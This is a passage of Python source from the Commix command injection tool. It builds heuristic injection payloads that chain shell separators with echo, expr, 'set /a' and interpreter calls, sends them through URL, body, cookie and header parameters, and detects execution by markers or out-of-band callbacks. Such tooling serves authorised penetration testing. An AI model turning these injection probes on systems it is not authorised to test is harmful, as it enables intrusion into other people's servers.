#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import re
import os
import time
import random
import string
from src.core.parse import cmdline as menu
from src.utils import logs
from src.utils import settings
from src.utils import common
from src.utils import session_handler
from src.core.requests import headers
from src.core.requests import requests
from src.core.requests import parameters
from src.core.modules import modules_handler
from src.core.requests import authentication
from src.core.controller import checks
from src.thirdparty.six.moves import urllib as _urllib
from src.core.techniques.time_based import tb_handler
from src.core.techniques.oob import oob_handler
from src.core.techniques.file_based import fb_handler
from src.core.techniques.tempfile_based import tfb_handler
from src.core.techniques.results_based import rb_handler
from src.core.techniques.boolean_based import bb_handler
from src.core.eval import eb_handler

"""
Command Injection and exploitation controller.
Checks if the testable parameter is exploitable.
"""

"""
Generate fresh operands and markers per call; match the markers around the computed value to avoid false positives.
"""
def basic_payload_generator():
  rand_a = random.randint(1, 10000)
  rand_b = random.randint(1, 10000)
  calc_string = str(rand_a) + "+" + str(rand_b)
  marker1 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  marker2 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  marker3 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  # A pair of markers to each repetition below, rather than the one pair to all three, so the
  # repetition that answered can be told from the ones that did not.
  marker4 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  marker5 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  marker6 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))
  marker7 = ''.join(random.choice(string.ascii_uppercase) for _ in range(6))

  suffix = ""
  if checks.using_backticks():
    # 'expr' wants its operands as separate arguments - given one, it echoes the string back
    # instead of adding anything up.
    prefix = "expr "
    calc_string = str(rand_a) + settings.SINGLE_WHITESPACE + "+" + settings.SINGLE_WHITESPACE + str(rand_b)
  else:
    prefix = "("
    suffix = ")"

  if settings.SKIP_CALC:
    # '--skip-calc' covers the detection phase, and the heuristic is part of it - so what the target
    # has to print back between the markers is a marker it had to run a command to produce.
    expected = marker3
    settings.BASIC_STRING = checks.print_marker(marker3)
    # Run through 'cmd /c', since a bare 'echo' is a command a Unix shell runs too and would answer for it.
    windows_proof = "cmd /c echo " + marker3
    alter_interpreter_basic_string = " -c \"print('" + marker3 + "')\""
  else:
    expected = str(rand_a + rand_b)
    settings.BASIC_STRING = prefix + calc_string + suffix
    windows_proof = "set /a " + settings.BASIC_STRING
    alter_interpreter_basic_string = " -c \"print(int(" + calc_string + "))\""

  """
  The same proof behind each separator, and - where nothing has chosen the printing for this run -
  not all three printed with the same name.

  Both names go into payloads elsewhere one at a time, so a target refusing either refuses every
  payload carrying it, this test's own included, and the run reads as a parameter with no way in
  rather than as a name being turned away. Written here with both, each repetition behind its own
  pair of markers: the repetition that comes back names what the target still prints with, and the
  test answers at all where it would otherwise have come back empty. The separator varies with it,
  so which of the two did the work is not settled by one answer - it is read as what is worth
  trying, not as what was proven. Left alone where the run has a printing of its own, asked for or
  adopted, since putting the other name back is the opposite of what the script was loaded for.

  The other name goes last rather than in the middle. Written ';A&B|C', the shell hands B's output
  to C instead of to the page, so B is the one repetition nothing can be read from - measured, the
  three print 'A C' and never B. The two that are read are the first and the last, so those are
  the two that carry a name each.
  """
  echoed = (True, True, True) if settings.PRINT_WITH_ECHO else (False, False, True)
  pairs = ((marker1, marker2), (marker4, marker5), (marker6, marker7))
  proofs = [checks.print_words(opening + settings.CMD_SUB_PREFIX + settings.BASIC_STRING + settings.CMD_SUB_SUFFIX + closing, with_echo=as_echo)
            for (opening, closing), as_echo in zip(pairs, echoed)]
  settings.BASIC_COMMAND_INJECTION_PAYLOADS = [";" + proofs[0] + "&" + proofs[1] + "|" + proofs[2],
                                              "|echo " + marker1 + "&" + windows_proof + "&echo " + marker2 +
                                              "&echo " + marker1 + "&" + windows_proof + "&echo " + marker2
                                              ]
  settings.ALTER_INTERPRETER_BASIC_COMMAND_INJECTION_PAYLOADS = [";echo " + marker1 + settings.CMD_SUB_PREFIX + settings.LINUX_PYTHON_INTERPRETER + alter_interpreter_basic_string + settings.CMD_SUB_SUFFIX + marker2 +
                                              "&echo " + marker1 + settings.CMD_SUB_PREFIX + settings.LINUX_PYTHON_INTERPRETER + alter_interpreter_basic_string + settings.CMD_SUB_SUFFIX + marker2 +
                                              "|echo " + marker1 + settings.CMD_SUB_PREFIX + settings.LINUX_PYTHON_INTERPRETER + alter_interpreter_basic_string + settings.CMD_SUB_SUFFIX + marker2,
                                              "|echo " + marker1 + "&for /f \"tokens=* eol=\" %i in ('cmd /c " + settings.WIN_PYTHON_INTERPRETER + alter_interpreter_basic_string + "') do @set /p=%i" + settings.CMD_NUL + "&echo " + marker2 +
                                              "&echo " + marker1 + "&for /f \"tokens=* eol=\" %i in ('cmd /c " + settings.WIN_PYTHON_INTERPRETER + alter_interpreter_basic_string + "') do @set /p=%i" + settings.CMD_NUL + "&echo " + marker2
                                              ]
  def _answer(pair):
    return re.escape(pair[0]) + r"\s*" + re.escape(expected) + r"\s*" + re.escape(pair[1])
  # Kept by the name each repetition printed with, so an answer carrying one and not the other says
  # which is still getting through; the whole of it is what the test itself is read against.
  settings.BASIC_COMMAND_INJECTION_RESULTS = {"echo": "|".join(_answer(pair) for pair, as_echo in zip(pairs, echoed) if as_echo),
                                              "printf": "|".join(_answer(pair) for pair, as_echo in zip(pairs, echoed) if not as_echo)}
  settings.BASIC_COMMAND_INJECTION_RESULT = "|".join(_answer(pair) for pair in pairs)

"""
Initializing basic level check status
"""
def basic_level_checks():
  settings.TIME_RELATED_ATTACK = False
  settings.SKIP_CODE_INJECTIONS = None
  settings.SKIP_COMMAND_INJECTIONS = None
  settings.IDENTIFIED_COMMAND_INJECTION = False
  settings.IDENTIFIED_WARNINGS = False
  settings.IDENTIFIED_EVAL_PROBE = False

"""
Take the state one parameter's testing leaves behind back to what it was before.

What was learned about one parameter is not the next one's: a technique that answered for it, and a
value of its own that turned out not to be needed, would otherwise still be standing when the next
parameter is judged - and the verdict on that parameter read off them.
"""
def reset_parameter_state():
  # What the last parameter's stored finding brought in - its options, its tamper state - is put
  # back, so this parameter is tested with what the run was given rather than with the last one's.
  checks.put_back_replayed_state()
  # And the substitution a retry on the last parameter switched to: kept for the rest of that one,
  # it is not this parameter's - unless the run was told to use backticks throughout.
  if "backticks" not in str(settings.USER_APPLIED_TAMPER or ""):
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
  # The other technique states are put back as each technique starts; this one is reached as a
  # fallback from the file-based technique instead, so nothing else clears it.
  settings.TEMPFILE_BASED_STATE = False
  # Nor the output file the last parameter wrote: this one writes, stores and deletes a file of its own.
  settings.CUSTOM_FILENAME = ""
  settings.SWEPT_WHITESPACES = set()
  # How one parameter carried its value says nothing about how the next one carries its own.
  settings.VALUE_ENCODING = None
  # Nor what was answered about a lagging target for it: each parameter is asked for itself.
  settings.LAGGING_CHOICES = {}
  # What is held back for this parameter gets a place of its own, not the last one's.
  settings.PARAMETER_PLACE_STATE = None
  # Nor which client the out-of-band heuristic heard from, and which it did not, on the last one.
  settings.OOB_HEURISTIC_TRANSPORT, settings.OOB_HEURISTIC_HTTP_SILENT = "", []
  # Nor which client the last one was found with: only one named with '--oob-transport' holds for every parameter.
  if not menu.options.oob_transport:
    settings.OOB_TRANSPORT = ""
  # Whether a parameter needs the value it was given is asked of that parameter alone.
  settings.TESTABLE_VALUE_OPTIMIZED = False
  # And what stood in for the last parameter's value says nothing about this one's, which is tested
  # with its own until a probe of its own drops it - a finding of this parameter's written out with
  # the last one's value in front of it names a request nobody sent.
  settings.TESTABLE_VALUE_STOOD_IN_FOR = ""
  # Narrowed below for one parameter at a time, and put back here so the next one is tested with
  # the techniques the run was given rather than with what the last parameter settled on.
  if settings.TECHNIQUES_BEFORE_NARROWING is None:
    settings.TECHNIQUES_BEFORE_NARROWING = menu.options.tech
  else:
    menu.options.tech = settings.TECHNIQUES_BEFORE_NARROWING
  # Likewise the code injection switch: an offer accepted for one parameter whose heuristic found an
  # evaluation sink is not a reason to stop testing the next one for command injection.
  menu.options.eval_sink = settings.EVAL_SINK_RESUMED or given_eval_sink()

"""
The '--eval' the run was given, read before anything the run decides for a parameter changes it.
"""
def given_eval_sink():
  if not settings.EVAL_SINK_CAPTURED:
    settings.EVAL_SINK_GIVEN, settings.EVAL_SINK_CAPTURED = menu.options.eval_sink, True
  return settings.EVAL_SINK_GIVEN

"""
Initializing HTTP Headers parameters injection status
"""
def init_http_header_injection_status():
  settings.HTTP_HEADERS_INJECTION = None
  settings.USER_AGENT_INJECTION = None
  settings.REFERER_INJECTION = None
  settings.HOST_INJECTION = None

"""
Initializing Cookie parameters injection status
"""
def init_cookie_injection_status():
  settings.COOKIE_INJECTION = None

"""
What kind of body a parameter sits in, for the line that names it: a parameter of the query string is not in the body, whatever the body is.
"""
def body_kind_label(place):
  if place == settings.HTTPMETHOD.GET:
    return ""
  return ('', ' JSON')[settings.IS_JSON] + ('', ' SOAP/XML')[settings.IS_XML] + ('', ' multipart')[settings.IS_MULTIPART]

"""
Check for previously stored sessions.
"""
def check_for_stored_sessions(url, check_parameter, http_request_method, place):
  settings.STORED_TECHNIQUES = {}
  # Kept for the whole of the parameter's testing, which records and looks up its findings by place as well as by name.
  settings.INJECTION_PLACE = place
  settings.EVAL_SINK_RESUMED = None
  if not menu.options.ignore_session and not menu.options.flush_session:
    if os.path.isfile(settings.SESSION_FILE) and not settings.REQUIRED_AUTHENTICATION:
      # A code sink found on an earlier run is resumed in the language it was found in where '--eval' names none, as the findings stored with it are.
      forced = False
      if not given_eval_sink():
        settings.EVAL_SINK_RESUMED = session_handler.stored_eval_language(url, check_parameter, http_request_method, place, unless_command=True)
      elif given_eval_sink() not in (settings.EVAL_ALL_LANGUAGES, None):
        stored = session_handler.stored_eval_language(url, check_parameter, http_request_method, place)
        if stored and stored != given_eval_sink():
          message = "You provided '" + given_eval_sink() + "' as the evaluated language, but based on past scan information on the target URL "
          message += "the code sink of the parameter '" + check_parameter + "' is '" + stored + "'. Do you really want to force the evaluated language? [y/N] "
          forced = common.read_input(message, default="N", check_batch=True) in settings.CHOICE_YES
          if not forced:
            settings.EVAL_SINK_RESUMED = stored
      menu.options.eval_sink = settings.EVAL_SINK_RESUMED or given_eval_sink()
      if settings.EVAL_SINK_RESUMED:
        settings.set_eval_grammar(settings.EVAL_SINK_RESUMED)
        if settings.VERBOSITY_LEVEL != 0:
          debug_msg = "Resuming the evaluated language '" + settings.EVAL_GRAMMAR.LABEL + "' from the stored session."
          settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
      # Findings made in another language are not the ones the forced one is tested for.
      if not forced:
        url, check_parameter = session_handler.check_stored_injection_points(url, check_parameter, http_request_method, place)
        # Load stored techniques once so each can resume without re-querying storage.
        settings.STORED_TECHNIQUES = session_handler.load_stored_techniques(url, check_parameter, http_request_method, place)
  return url, check_parameter

"""
Heuristic request(s)

Carried the way the exploitation requests carry it, pollution included: under '--smart' a negative
answer here is what leaves the parameter untested, so deciding that on an unpolluted request would
skip the parameter over an answer '--hpp' was given to change.
"""
def heuristic_request(url, http_request_method, check_parameter, payload, whitespace, place):
  data = None
  cookie = None
  tmp_url = url
  payload, prefix = parameters.prefixes(payload, prefix="")
  payload, suffix = parameters.suffixes(payload, suffix="")
  payload = checks.tamper_outside_single_quotes(payload, lambda part: part.replace(settings.SINGLE_WHITESPACE, settings.whitespace_as_written(whitespace)))
  payload = checks.perform_payload_modification(payload)
  # Written back the way the parameter's own value arrived, as every later request is.
  payload = checks.apply_value_encoding(payload)
  if settings.VERBOSITY_LEVEL >= 1:
    settings.print_data_to_stdout(settings.print_payload(payload))
  if menu.options.cookie and settings.INJECT_TAG in menu.options.cookie:
    payload = checks.payload_fixation(payload)
    # Percent-encode cookie values to safely handle delimiters and special characters, where the target decodes them.
    encoded_payload = checks.encode_cookie_payload(payload)
    cookie = checks.process_injectable_value(encoded_payload, menu.options.cookie).encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)
  else:
    cookie = checks.remove_tags(menu.options.cookie).encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)

  if not settings.IGNORE_USER_DEFINED_POST_DATA and menu.options.data and settings.INJECT_TAG in menu.options.data:
    # A structured body escapes for itself; a form-encoded one needs the payload encoded for it.
    # Escaped for the JSON string it goes into, as the techniques' own requests are.
    if settings.IS_JSON:
      body_payload = checks.escape_json_value(payload)
    elif settings.IS_GRAPHQL:
      body_payload = checks.graphql_escape_payload(payload)
    elif settings.IS_XML:
      body_payload = checks.xml_encode_payload(checks.strip_xml_forbidden(payload))
    elif settings.IS_MULTIPART:
      # A part's value is read as it is written, not URL-decoded.
      body_payload = payload
    else:
      body_payload = checks.encode_payload(payload)
    data = checks.restore_xml_layout(checks.process_injectable_value(body_payload, menu.options.data, pollute=True)).encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)
  else:
    if settings.USER_DEFINED_POST_DATA:
      settings.USER_DEFINED_POST_DATA = checks.remove_tags(settings.USER_DEFINED_POST_DATA)
      data = settings.USER_DEFINED_POST_DATA.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)
  if settings.INJECT_TAG in url:
    # Encode query string, preserving delimiters and configured parameter delimiter
    encoded_payload = checks.encode_payload(payload, url)
    tmp_url = checks.process_injectable_value(encoded_payload, url, pollute=True)
  else:
    tmp_url = checks.remove_tags(tmp_url)
    url = checks.remove_tags(url)

  request = _urllib.request.Request(tmp_url, data, method=http_request_method)
  if cookie:
    request.add_header(settings.COOKIE, cookie)
  # The payload is carried by the header itself here - 'headers.do_check' leaves the header alone
  # while its injection flag is set, so that this is the only value it is given.
  if check_parameter_in_http_header(check_parameter, place):
    # Named after the header itself, not after the place in its value ('user-agent#2').
    settings.CUSTOM_HEADER_NAME = (settings.CUSTOM_HEADER_NAME if place == settings.CUSTOM_HEADER_PLACE else place).title()
    if settings.INJECT_TAG in settings.CUSTOM_HEADER_VALUE:
      # The payload goes where the marker is, so whatever static text the header carries stays with
      # it - searched for the value as it stood, the marker having just been taken out of it, the
      # replacement matched nothing and the header went out carrying no payload at all.
      request.add_header(settings.CUSTOM_HEADER_NAME, settings.CUSTOM_HEADER_VALUE.replace(settings.INJECT_TAG, payload).encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER))
    else:
      request.add_header(settings.CUSTOM_HEADER_NAME, payload.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER))
  headers.do_check(request)
  response = requests.get_request_response(request, read_error_page=True)
  return response, url

"""
Announce what the heuristic found. One wording for every channel it can come back over, and for
either sink - which technique answered is the technique's business, not something to commit to
while still guessing. All the heuristic is entitled to add is what it happened to learn on the way,
which goes in the parenthesis its caller hands over.
"""
def announce_heuristic_finding(detail):
  info_msg = "Heuristic (basic) test shows that "
  info_msg += settings.CHECKING_PARAMETER + " might be injectable (" + detail + ")."
  settings.print_data_to_stdout(settings.print_bold_info_msg(info_msg))

"""
Heuristic (basic) test for command injection
"""
"""
Whether the parameter's own value is needed to reach the sink, asked while the heuristic still holds
the payload that reached it.

The value belongs to the target, and what the target does with it is what takes the time: an address
it pings answers in seconds where one it cannot resolve answers at once, and a scan sends hundreds of
requests before it is finished. The same question asked twice, once with the value and once with a
short random one, says whether any of that waiting buys anything.

Asked here rather than once a technique is confirmed, which is where it was asked before: by then the
heuristics, every boundary and the whole timing model have been paid for at the slow value's price,
and only what came after could be made cheap.

Nothing is assumed from it. The value is dropped only where the same marker comes back without it,
the sink having demonstrably run either way - and where the pass that follows confirms nothing at
all, the value is put back and the pass is made again, so no sink is lost to an optimisation.
"""
def probe_skip_testable_value_early(url, http_request_method, check_parameter, payload, whitespace, place):
  if settings.TESTABLE_VALUE_OPTIMIZED or not settings.TESTABLE_VALUE or settings.VALUE_SKIP_REFUSED:
    return url
  marker = settings.TESTABLE_VALUE + settings.INJECT_TAG
  in_data = bool(menu.options.data) and marker in menu.options.data
  in_url = marker in url
  if not in_data and not in_url:
    return url
  placeholder = ''.join(random.choice(string.ascii_uppercase) for _ in range(3))
  original_data, original_url, original_value = menu.options.data, url, settings.TESTABLE_VALUE
  if in_data:
    menu.options.data = menu.options.data.replace(marker, placeholder + settings.INJECT_TAG)
  else:
    url = url.replace(marker, placeholder + settings.INJECT_TAG)
  settings.TESTABLE_VALUE = placeholder
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking whether the parameter's own value is required to reach the sink, by sending "
    debug_msg += "the same payload with '" + placeholder + "' in place of '" + original_value + "'."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  answered = False
  try:
    response, _ = heuristic_request(url, http_request_method, check_parameter, payload, whitespace, place)
    if type(response) is not bool and response is not None:
      html_data = checks.process_page_content(response, action="decode")
      answered = bool(re.search(settings.BASIC_COMMAND_INJECTION_RESULT, html_data))
  except Exception:
    answered = False
  if not answered:
    menu.options.data = original_data
    settings.TESTABLE_VALUE = original_value
    return original_url
  settings.TESTABLE_VALUE_OPTIMIZED = True
  settings.TESTABLE_VALUE_STOOD_IN_FOR = original_value
  settings.VALUE_SKIPPED_EARLY = (original_value, placeholder, original_url, original_data)
  # Not recorded in the session here: what the sink answered is not yet what a technique confirmed,
  # and a stand-in this run goes on to refuse would be left for the next one to replay.
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "The parameter's own value is not required to reach the sink, so it is skipped for faster requests."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  return url

"""
Put the question of which shell the target runs, where nothing - the server banner, '--os', a payload
that executed, a stored session - has answered it. "No" is a fair answer and asks for both shells, and
the list of them the caller walks was drawn before it was said, so it is extended here.

Asked after the heuristic where there is one, and in its place where '--skip-heuristics' removed it:
skipping a test does not turn an unknown system into a Unix one.
"""
def settle_unknown_os(os_targets):
  if not settings.OS_IDENTIFICATION_PENDING:
    return
  settings.OS_IDENTIFICATION_PENDING = False
  warn_msg = "Unable to fingerprint the target operating system."
  if settings.OS_HINTED:
    warn_msg += " The server banner suggests '" + checks.target_os_label() + "', which says what answers HTTP and not which shell the command runs in."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  checks.define_target_os()
  if settings.CHECK_BOTH_OS:
    for candidate in [settings.OS.UNIX, settings.OS.WINDOWS][:settings.OS_CHECKS_NUM]:
      if candidate not in os_targets:
        os_targets.append(candidate)
  else:
    # An answer of "Unix-like" or "Windows" is the one shell to test, whichever the banner said.
    os_targets[:] = [settings.TARGET_OS]

def command_injection_heuristic_basic(url, http_request_method, check_parameter, place):
  check_parameter = check_parameter.lstrip().rstrip()
  checks.perform_payload_modification(payload="")
  basic_payload_generator()
  if menu.options.interpreter:
    basic_payloads = settings.ALTER_INTERPRETER_BASIC_COMMAND_INJECTION_PAYLOADS
  else:
    basic_payloads = settings.BASIC_COMMAND_INJECTION_PAYLOADS

  basic_payloads = [x.replace(settings.RANDOM_STRING_GENERATOR, settings.SINGLE_WHITESPACE.strip()) for x in basic_payloads]

  """
  One shape per shell, and only the shape worth sending.

  The two payloads are the same question asked in each shell's own syntax, so which of them answers
  is what names the shell. Where the operating system is already known - the banner said so, or
  '--os' did - the other shape cannot execute, and sending it only doubles the requests.
  """
  shaped = list(zip(basic_payloads, ("Unix-like", "Windows")))
  wanted = "Windows" if settings.TARGET_OS == settings.OS.WINDOWS else "Unix-like"
  if settings.IDENTIFIED_TARGET_OS or menu.options.os:
    shaped = [pair for pair in shaped if pair[1] == wanted] or shaped
  elif settings.OS_HINTED:
    # Only suggested by the banner, so the shape it names goes first and the other still follows - one more request where it was wrong, rather than a shell never tried.
    shaped.sort(key=lambda pair: pair[1] != wanted)

  settings.RESULTS_BASED_STATE = True
  try:
    for whitespace in settings.WHITESPACES:
      if not settings.IDENTIFIED_COMMAND_INJECTION:
        for payload, shell_os in shaped:
          response, url = heuristic_request(url, http_request_method, check_parameter, payload, whitespace, place)
          if type(response) is not bool and response is not None:
            html_data = checks.process_page_content(response, action="decode")
            match = re.search(settings.BASIC_COMMAND_INJECTION_RESULT, html_data)
            if match:
              settings.IDENTIFIED_COMMAND_INJECTION = True
              checks.note_printer_that_answered(html_data)
              # Asked while the payload that answered is still in hand, and before a technique has
              # spent a single request at the slow value's price.
              url = probe_skip_testable_value_early(url, http_request_method, check_parameter, payload, whitespace, place)
              # The token the rest of the code compares against, and then what was really shown.
              checks.set_target_os(shell_os)
              # A payload that ran answers what the banner could not, so nothing need be asked.
              settings.OS_IDENTIFICATION_PENDING = False
              announce_heuristic_finding("identified command shell type: '" + checks.target_shell_label() + "'")
              # A shell answering here says nothing about whether a string is also evaluated as
              # code, so it settles the question only where the code injection sink was not asked
              # for by name - otherwise every technique carrying it would skip itself, and the run
              # would report "not injectable" without having sent one of their payloads.
              if not menu.options.eval_sink:
                settings.SKIP_CODE_INJECTIONS = True
              elif not settings.COMMAND_SUGGESTED:
                settings.COMMAND_SUGGESTED = True
                """
                '--eval' names code injection, and naming it is what stops command injection from
                being tested at all - so a shell answering here would otherwise be found, reported
                and then left behind, with the run going on to look only for what it was told to.

                The option the user gave still wins by default: what is offered is dropping it,
                and a run that is not being watched keeps the option it was started with.
                """
                message = "The target answers as a command shell, so it is open to command injection as well. "
                message += "Do you want to test for that instead (i.e. without the '--eval' option)? [y/N] "
                settings.COMMAND_ACCEPTED = common.read_input(message, default="N", check_batch=True) in settings.CHOICE_YES
                if settings.COMMAND_ACCEPTED:
                  menu.options.eval_sink = False
                  settings.SKIP_CODE_INJECTIONS = True
              # Asked already, and accepted: this parameter, answering as a shell too, is tested the same way.
              elif settings.COMMAND_ACCEPTED:
                menu.options.eval_sink = False
                settings.SKIP_CODE_INJECTIONS = True
              break

    settings.RESULTS_BASED_STATE = False
    return url

  except (_urllib.error.URLError, _urllib.error.HTTPError) as err_msg:
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

"""
Heuristic (basic) test over the out-of-band channel.

The results-based test reads the sum back out of the response, so it is blind to exactly the points
'--oob' exists for. Without this, such a parameter is reported as probably not injectable - and with
'--smart' it would be skipped outright.
"""
def oob_heuristic_basic(url, http_request_method, check_parameter, place):
  from src.core.techniques.oob import oob_payloads as oob_payloads

  channel = checks.init_oob_channel()
  if channel is None:
    return url

  # Both, unless the results-based test already settled which one it is - or the user has said so
  # with '--os', which no heuristic of ours gets to overrule.
  target_systems = (settings.OS.UNIX, settings.OS.WINDOWS)
  if settings.IDENTIFIED_COMMAND_INJECTION or menu.options.os:
    target_systems = (settings.TARGET_OS,)

  # Said once, because these payloads break the rule the tested ones keep to: they chain several
  # separators and clients into one request, to spend one request rather than six on a yes/no.
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Chaining all separators and clients into a single heuristic request."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  attempts = []
  for target_os in target_systems:
    payload, probes = oob_payloads.heuristic_payload(channel, target_os)
    if settings.VERBOSITY_LEVEL != 0:
      settings.print_data_to_stdout(settings.print_payload(payload))
    heuristic_request(url, http_request_method, check_parameter, payload, settings.WHITESPACES[0], place)
    attempts.append((target_os, probes))

  # A name lookup beats an HTTPS round trip almost every time, so the client that answers first is
  # nearly always the one least worth leading with. Once only a lookup has landed, hold the window
  # open a little longer for an HTTP client rather than settling on the spot.
  def _http_first():
    best = None
    for target_os, probes in attempts:
      for token, transport in probes:
        if not channel.seen(token, protocol=oob_payloads.required_protocol(transport)):
          continue
        if oob_payloads.required_protocol(transport) == "http":
          return (target_os, transport)
        if best is None:
          best = (target_os, transport)
    return best

  channel.poll_now()
  answered = None
  deadline = time.time() + settings.OOB_TIMEOUT
  while True:
    answered = _http_first()
    if answered is not None:
      if oob_payloads.required_protocol(answered[1]) == "http":
        break
      # Only a lookup so far - give an HTTP client a brief grace period to follow it in.
      deadline = min(deadline, time.time() + settings.OOB_HTTP_GRACE)
    # Tested after the read, so what the last poll brought in is still looked at.
    if time.time() >= deadline:
      break
    # Asked for every round: the idle interval would hold the answer back for seconds after it lands.
    channel.poll_now()
    time.sleep(settings.OOB_WAIT_POLL_INTERVAL)

  if answered is None:
    return url

  target_os, transport = answered
  # The lookup came back, so the payload around it ran - and any HTTP client in that same payload
  # has already had its chance on a boundary that works. Naming them here keeps the sweep from
  # asking them again on every boundary it tries.
  if oob_payloads.required_protocol(transport) == "dns":
    silent = [candidate for _, probes in attempts for token, candidate in probes
              if oob_payloads.required_protocol(candidate) == "http" and not channel.seen(token, protocol="http")]
    settings.OOB_HEURISTIC_HTTP_SILENT = list(dict.fromkeys(silent))
  # Already identified means the results-based test got there first, so the interaction is not
  # news - which client the target answered on still is, and the sweep leads with it.
  already_identified = settings.IDENTIFIED_COMMAND_INJECTION
  settings.IDENTIFIED_COMMAND_INJECTION = True
  settings.OOB_HEURISTIC_TRANSPORT = transport
  # A shell reaching out says nothing about whether a string is also evaluated as code, so it
  # settles the question only where the code injection sink was not asked for by name - the
  # technique carrying that sink reads this flag, and would otherwise skip itself over an answer
  # given in the shell's own language, the way the results-based heuristic above already guards.
  if not menu.options.eval_sink:
    settings.SKIP_CODE_INJECTIONS = True
  if already_identified:
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "The target answered out-of-band over '" + transport + "'."
      settings.print_data_to_stdout(settings.print_bold_debug_msg(debug_msg))
    return url
  # Settled only where the client that answered belongs to one of them: a shared one says the
  # command ran, not which shell ran it, and the sweep is better off still asking than led by a
  # guess it would then build every payload on.
  if not menu.options.os and oob_payloads.transport_identifies_os(transport):
    settings.TARGET_OS = target_os
    announce_heuristic_finding("identified command shell type: '" + checks.target_shell_label() + "'")
  else:
    announce_heuristic_finding("answered out-of-band over '" + transport + "'")
  return url

"""
Heuristic (basic) test for code injection warnings
"""
def code_injections_heuristic_basic(url, http_request_method, check_parameter, place):
  check_parameter = check_parameter.lstrip().rstrip()
  # What the probe answered with. A complaint from the interpreter names the language without
  # naming a version, so the language is all there is to report in that case.
  detail = "identified evaluated language: '" + settings.EVAL_GRAMMAR.LABEL + "'"
  settings.EVAL_BASED_STATE = True
  # A command-only tamper (e.g. 'printfoctal') was still compatible the last time dependencies were
  # checked, before this probe's own eval syntax made it not - re-checked now, or it would corrupt
  # these payloads into something no language reads back the way the probe needs.
  if menu.options.tamper:
    checks.tamper_scripts(stored_tamper_scripts=True)
  try:
    whitespace = settings.SINGLE_WHITESPACE
    if (not settings.IDENTIFIED_WARNINGS and not settings.IDENTIFIED_EVAL_PROBE):
      """
      A complaint is worth less than a version, so one does not end the search.

      Which boundary reaches the sink is what the sweep is for, and the ones that miss tend to make
      the interpreter complain - so stopping at the first complaint reports the language and never
      learns the version a later boundary would have answered with. A version ends it; a complaint
      is remembered and the rest are tried.
      """
      """
      Where no language was named, each supported one is probed with its own payloads.

      Nothing about the target says which language is evaluating the string, and a probe written for
      one of them means nothing to another - so asking only the default answered for that language
      and reported the parameter as not injectable for every other.

      Whichever language answers is left in force, so the techniques that follow speak the one the
      heuristic found rather than starting the search over.
      """
      if not menu.options.eval_sink or menu.options.eval_sink == settings.EVAL_ALL_LANGUAGES:
        languages = settings.SUPPORTED_EVAL_LANGUAGES
        # Whichever the target named for itself goes first - the others still follow, since a
        # header says what runs the page, not what evaluates a string inside it.
        if settings.IDENTIFIED_EVAL_LANGUAGE in languages:
          languages = (settings.IDENTIFIED_EVAL_LANGUAGE,) + tuple(
            _ for _ in languages if _ != settings.IDENTIFIED_EVAL_LANGUAGE)
      else:
        languages = (settings.EVAL_GRAMMAR.NAME,)
      # Which language's own probe answered. The sweep goes on past a complaint to look for a
      # version, so the grammar left in force at the end is the last language tried rather than
      # the one that answered, and the switch below would name that one instead.
      answered_language = None
      # How many of a language's own warning words its answer carried - two languages can share one, and the one that carried more is the one that answered.
      warning_score = 0
      for language in languages:
        settings.set_eval_grammar(language)
        if len(languages) > 1 and settings.VERBOSITY_LEVEL != 0:
          debug_msg = "Testing the '" + settings.EVAL_GRAMMAR.LABEL + "' language."
          settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
        for payload in settings.EVAL_PROBE_PAYLOADS:
          response, url = heuristic_request(url, http_request_method, check_parameter, payload, whitespace, place)
          if type(response) is not bool and response is not None:
            html_data = checks.process_page_content(response, action="decode")
            match = re.search(settings.EVAL_PROBE_REGEX, html_data)
            if match:
              version, value = match.group(1), settings.TESTABLE_VALUE or ""
              # The parameter's own value may stand right before the version on the page.
              if value.isdigit() and version.startswith(value) and version[len(value):][:1].isdigit():
                version = version[len(value):]
              detail = "identified " + settings.EVAL_GRAMMAR.LABEL + " version: '" + version + "'"
              settings.IDENTIFIED_EVAL_PROBE = True
              answered_language = language
              break
            # A plain shell error (the probe reached a shell, not an interpreter) can still contain
            # one of these words by coincidence - 'syntax error' reads the same complaint from
            # 'sh' as it does from Perl. Where the response is one of those, the word is the
            # shell's, not the language's, so it is not treated as evidence of an eval sink.
            # An interpreter's own error is that evidence, so only a shell's sets the page aside.
            baseline = settings.ORIGINAL_PAGE or ""
            # Nor is a value the application failed to cast, a complaint from before any language read it.
            casted = any(_ in html_data and _ not in baseline for _ in settings.CAST_ERROR_SIGNATURES)
            if not casted and not checks.extract_error_message(html_data, settings.SHELL_ONLY_ERROR_REGEXES):
              # A word the page was already carrying before anything was sent to it is the page's
              # own - prose that happens to name an error reads exactly like one reported, and a
